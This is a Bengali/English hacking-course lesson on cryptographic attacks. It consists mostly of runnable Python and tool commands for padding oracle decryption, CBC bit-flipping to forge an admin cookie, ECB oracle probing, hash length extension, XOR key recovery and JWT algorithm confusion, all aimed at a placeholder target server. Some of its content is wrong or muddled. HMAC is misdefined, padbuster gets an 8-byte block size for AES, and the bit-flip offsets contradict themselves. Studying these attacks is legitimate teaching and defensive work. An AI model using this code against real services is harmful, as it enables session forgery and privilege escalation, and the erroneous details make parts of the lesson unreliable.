# ক্লাস ০৯: Cryptography Attacks — Padding Oracle, CBC Flip, Hash Extension 🔐

> **লেভেল:** Advanced | **সময়:** ৬ ঘণ্টা | **পূর্বশর্ত:** Math basics, Python scripting (v5 ক্লাস ০৬)

---

## 🎯 এই ক্লাসে যা শিখব

- Cryptography basics ও common mistakes
- Padding Oracle Attack (CBC mode decryption)
- CBC Bit-Flipping Attack
- ECB mode weakness (oracle)
- Hash Length Extension Attack
- MD5 collision attacks
- XOR cipher attacks
- JWT Algorithm confusion (RS256 → HS256)
- Custom weak crypto breaking

---

## 🔑 Crypto Basics for Hackers

```
কোন algorithm ভাঙা যায়?

AES-ECB      → ভাঙা! (oracle attack, pattern leakage)
AES-CBC      → কিছু attacks (padding oracle, bit flip)
AES-GCM      → শক্তিশালী (nonce reuse = ভাঙা!)
RC4          → ভাঙা! (statistical analysis)
DES/3DES     → ভাঙা! (brute force / SWEET32)

MD5          → collision ভাঙা! (length extension, collision)
SHA1         → collision ভাঙা! (SHAttered)
SHA256/SHA3  → শক্তিশালী

RSA < 1024   → ভাঙা! (factor with GNFS)
RSA 2048     → শক্তিশালী (সঠিক padding দিয়ে)
RSA PKCS1v1.5 → Bleichenbacher attack!

Rule of thumb:
→ অনিরাপদ: ECB mode, CBC without padding check, MD5/SHA1 hmac, custom crypto
→ নিরাপদ: AES-GCM, ChaCha20-Poly1305, SHA-256/SHA-3
```

---

## 🔓 Padding Oracle Attack

```python
# ══════════════════════════════════════
# WHAT IS PADDING ORACLE?
# ══════════════════════════════════════
# AES-CBC decryption:
# Plaintext = Decrypt(Ciphertext) XOR Previous_Block
# PKCS7 padding: block size = 16
# Valid padding: ...0x01 / ...0x02 0x02 / ...0x03 0x03 0x03

# Oracle: server tells us if padding is VALID or INVALID
# → We can decrypt any ciphertext without the key!

# TIME: ~128 requests per byte, 16 bytes/block = 2048 req/block

# ══════════════════════════════════════
# MANUAL PADDING ORACLE
# ══════════════════════════════════════
# Example: Flask session cookie (encrypted with AES-CBC)
# Error message reveals padding: "Invalid padding" vs "Decryption failed"

import requests, base64

BASE_URL = "https://target.com"

def check_padding(ciphertext_b64):
    """Send ciphertext to server, check if padding is valid"""
    cookies = {"session": ciphertext_b64}
    r = requests.get(BASE_URL + "/dashboard", cookies=cookies)

    # Padding valid → different response (might be 200, might be different error)
    if "PaddingError" not in r.text and "Invalid" not in r.text:
        return True
    return False

def decrypt_block(prev_block, curr_block):
    """Decrypt one AES-CBC block using padding oracle"""
    decrypted = bytearray(16)
    intermediate = bytearray(16)

    for byte_pos in range(15, -1, -1):  # right to left
        padding_byte = 16 - byte_pos

        # Build crafted previous block
        crafted = bytearray(16)
        # Set already-found bytes:
        for j in range(byte_pos + 1, 16):
            crafted[j] = intermediate[j] ^ padding_byte

        # Brute force current byte:
        for guess in range(256):
            crafted[byte_pos] = guess

            # Send: crafted_block + curr_block
            payload = bytes(crafted) + bytes(curr_block)
            payload_b64 = base64.b64encode(payload).decode()

            if check_padding(payload_b64):
                # Found! intermediate[byte_pos] = guess ^ padding_byte
                intermediate[byte_pos] = guess ^ padding_byte
                decrypted[byte_pos] = intermediate[byte_pos] ^ prev_block[byte_pos]
                print(f"[+] Byte {byte_pos}: {chr(decrypted[byte_pos])}")
                break

    return bytes(decrypted)

# ══════════════════════════════════════
# PADBUSTER (AUTOMATED)
# ══════════════════════════════════════
# padbuster tool:
sudo apt install padbuster
# Or: gem install padbuster

# Usage:
padbuster https://target.com/login ENCRYPTED_COOKIE 8 \
    --cookies "session=ENCRYPTED" \
    --encoding 0  # 0=base64, 1=hex, 2=base64url

# Decrypt AND encrypt arbitrary plaintext!
padbuster https://target.com/login ENCRYPTED_COOKIE 8 \
    --cookies "session=ENCRYPTED" \
    --plaintext '{"user":"admin","role":"admin"}'

# ══════════════════════════════════════
# ORACLE TIMING ATTACKS
# ══════════════════════════════════════
# Some servers don't show error text but take different TIME
# Measure response time → valid = fast, invalid = slow (or vice versa)

import time, requests

def check_padding_timing(ciphertext_b64):
    start = time.time()
    requests.get(BASE_URL, cookies={"session": ciphertext_b64})
    elapsed = time.time() - start
    return elapsed < 0.1  # fast = valid padding (example threshold)
```

---

## 🔄 CBC Bit-Flipping Attack

```python
# ══════════════════════════════════════
# WHAT IS CBC BIT-FLIPPING?
# ══════════════════════════════════════
# Plaintext[n] = Decrypt(Cipher[n]) XOR Cipher[n-1]
# Flip bit in Cipher[n-1] → flip corresponding bit in Plaintext[n]!
# No key needed → modify plaintext without decryption!

# Example: encrypted cookie = {"role":"user","id":123}
# Attack: change "user" → "admi"n-like string

import base64

def flip_bits(ciphertext, byte_offset, original_byte, new_byte):
    """Flip bits in ciphertext to change plaintext"""
    ct = bytearray(base64.b64decode(ciphertext))

    # In CBC, modifying ciphertext[i] changes plaintext[i + block_size]
    # Block size = 16 bytes for AES
    # byte_offset is in the PREVIOUS block (n-1) to affect block n

    ct[byte_offset] ^= ord(original_byte) ^ ord(new_byte)
    return base64.b64encode(bytes(ct)).decode()

# Example: session token is AES-CBC encrypted
# First block (IV): xxxxxxxxxxxxxxxx
# Second block: {"role":"user","i
# Third block: d":123}         (padded)

# Block layout:
# Offset 16-32 = second block of plaintext
# To change plaintext char at position 21 (the 'u' in "user"):
# We modify ciphertext byte at position: 21 - 16 = 5 (in first/IV block)

# Find offset of "user" → change to "admi"(n-like value):
BLOCK_SIZE = 16
ROLE_START = 9   # {"role":"X → position X = 9 in ciphertext block?

original = "u"
target = "a"
modified = flip_bits(original_cookie, ROLE_START, original, target)

# Also change "ser}" → "dmin":
modified = flip_bits(modified, ROLE_START+1, "s", "d")
modified = flip_bits(modified, ROLE_START+2, "e", "m")
modified = flip_bits(modified, ROLE_START+3, "r", "i")

# Send modified cookie → might get admin access!
requests.get("https://target.com/admin",
             cookies={"session": modified})
```

---

## 🟫 ECB Mode Attacks

```python
# ══════════════════════════════════════
# ECB ORACLE ATTACK
# ══════════════════════════════════════
# AES-ECB: each 16-byte block encrypted INDEPENDENTLY
# Same plaintext → same ciphertext!
# → Attackers can detect patterns ও control output!

# Example: Registration form
# Email field included in encrypted token: user=EMAIL&role=user
# ECB mode → we control what gets encrypted!

# Attack: Align so that "admin" lands in its own block
def ecb_attack(register_func):
    """Recover secret suffix via ECB oracle"""
    # Test if ECB: send long repeated input
    payload = "A" * 32  # 2 blocks of same data
    token = register_func(payload + "@test.com")

    # Decode base64 token and check if blocks repeat:
    ciphertext = base64.b64decode(token)
    blocks = [ciphertext[i:i+16] for i in range(0, len(ciphertext), 16)]

    if len(set([b.hex() for b in blocks])) < len(blocks):
        print("[!] ECB mode detected! Identical plaintext = identical ciphertext blocks")

    # Find block boundaries: send 1,2,3... A's until ciphertext length jumps
    for i in range(1, 33):
        token = register_func("A" * i + "@test.com")
        ct = base64.b64decode(token)
        print(f"Input length: {i}, Ciphertext length: {len(ct)}")
        # When it jumps by 16 → found block boundary!

    # Craft input to control block content and decrypt byte by byte
```

---

## 🔗 Hash Length Extension Attack

```python
# ══════════════════════════════════════
# WHAT IS HASH LENGTH EXTENSION?
# ══════════════════════════════════════
# Vulnerable: HMAC-like construction using: hash(secret || message)
# (NOT proper HMAC which is hash(secret || hash(secret || message)))
#
# Attack: Extend message without knowing secret!
# Valid: sign(secret, "user=bob") → hash1
# Attack: Create sign(secret, "user=bob&admin=1") without knowing secret!

# ══════════════════════════════════════
# USING HASH_EXTENDER
# ══════════════════════════════════════
# Install:
git clone https://github.com/iagox86/hash_extender
cd hash_extender && make

# Usage:
./hash_extender \
    --data "user=bob" \
    --secret 8 \
    --append "&admin=1" \
    --signature "ORIGINAL_HASH_HEX" \
    --format sha256

# Output:
# New signature: EXTENDED_HASH
# New string (hex): 757365723d626f62800000000000000000000000000000000000000000000000000000000000000000000000000000000000000000260000000000000026e61646d696e3d31

# Decode the new string and send with new signature!

# ══════════════════════════════════════
# PYTHON IMPLEMENTATION
# ══════════════════════════════════════
# Using hlextend library:
pip3 install hlextend

import hlextend
sha = hlextend.new('sha256')

# Known: data, original_signature, secret_length
original_data = b"user=bob"
original_sig = "abc123..."  # hex
secret_len = 8  # guessing secret is 8 bytes

extension = b"&admin=1"
new_sig, new_data = sha.extend(extension, original_data, secret_len, original_sig)
print(f"Extended data: {new_data}")
print(f"New signature: {new_sig}")

# Try different secret lengths 1-20:
for secret_len in range(1, 21):
    new_sig, new_data = sha.extend(extension, original_data, secret_len, original_sig)
    # Send to server and check if valid!
```

---

## 🔀 XOR Cipher Breaking

```python
# ══════════════════════════════════════
# SINGLE-BYTE XOR (frequency analysis)
# ══════════════════════════════════════
def crack_single_xor(ciphertext_bytes):
    """Break single-byte XOR using English letter frequency"""
    best_score = 0
    best_key = None
    best_plain = None

    for key in range(256):
        plaintext = bytes([b ^ key for b in ciphertext_bytes])
        # Score by English letter frequency:
        score = sum(1 for c in plaintext if chr(c).lower() in 'etaoinshrdlu ')
        if score > best_score:
            best_score = score
            best_key = key
            best_plain = plaintext

    return best_key, best_plain

# ══════════════════════════════════════
# REPEATING XOR (VIGENERE-STYLE)
# ══════════════════════════════════════
def find_key_length(ct, max_len=40):
    """Find XOR key length using Hamming distance"""
    import itertools

    best_len = None
    best_dist = float('inf')

    for keylen in range(2, max_len):
        # Take first few blocks and measure average Hamming distance
        blocks = [ct[i:i+keylen] for i in range(0, min(8*keylen, len(ct)), keylen)]
        pairs = list(itertools.combinations(blocks[:4], 2))

        dists = []
        for b1, b2 in pairs:
            dist = sum(bin(a^b).count('1') for a,b in zip(b1,b2))
            dists.append(dist / keylen)

        avg = sum(dists) / len(dists)
        if avg < best_dist:
            best_dist = avg
            best_len = keylen

    return best_len

def crack_repeating_xor(ciphertext_bytes):
    keylen = find_key_length(ciphertext_bytes)
    print(f"[*] Likely key length: {keylen}")

    key = []
    for i in range(keylen):
        # Every keylen-th byte was XOR'd with same key byte
        block = bytes([ciphertext_bytes[j] for j in range(i, len(ciphertext_bytes), keylen)])
        k, _ = crack_single_xor(block)
        key.append(k)

    key_bytes = bytes(key)
    print(f"[*] Key: {key_bytes}")

    plaintext = bytes([b ^ key_bytes[i % keylen] for i, b in enumerate(ciphertext_bytes)])
    print(f"[*] Plaintext: {plaintext.decode(errors='replace')}")

    return key_bytes, plaintext
```

---

## 🎩 Pro Tips

```bash
# Tip 1: CyberChef is your best friend for crypto analysis
# https://gchq.github.io/CyberChef
# Quickly test: XOR, base64, hex, hash, AES, rot13 etc.

# Tip 2: Identify cipher mode from ciphertext patterns
# ECB: encrypted identical 16-byte blocks visible in ciphertext
# Check: if ciphertext has repeating 32-char hex segments → ECB!

# Tip 3: JWT RS256 → HS256 confusion
# If JWT uses RS256 (public/private key):
# Attacker uses the PUBLIC KEY as HMAC secret for HS256!
# Create HS256 JWT signed with server's PUBLIC key
# Server might validate it thinking it's HS256!
# CVSSv3: 9.8 Critical!

# Tool: jwt_tool.py
pip3 install jwt_tool
python3 jwt_tool.py -t https://target.com/api -M at
python3 jwt_tool.py TOKEN -X a  # Algorithm confusion attack!

# Tip 4: Nonce reuse in AES-GCM = catastrophic
# If same nonce used twice → attacker can XOR ciphertexts!
# Key can be recovered from two messages!
# Look for: encrypted_data with same first 12 bytes (nonce)

# Tip 5: CTF tools
# Crpyto challenges: SageMath, pycryptodome, gmpy2
pip3 install pycryptodome gmpy2
# SageMath: https://www.sagemath.org/
```

---

## ✅ চেকলিস্ট

- [ ] ECB mode detection করেছি repeating plaintext test দিয়ে
- [ ] Padding Oracle attack বুঝেছি ও padbuster use করেছি
- [ ] CBC bit-flipping করে "user" → "admi" পরিবর্তন করেছি
- [ ] Hash length extension attack করেছি hash_extender দিয়ে
- [ ] Single-byte XOR Python দিয়ে crack করেছি
- [ ] JWT algorithm confusion (RS256→HS256) করেছি jwt_tool দিয়ে
- [ ] CryptoPals challenge প্রথম ৮টি solve করেছি (cryptopals.com)
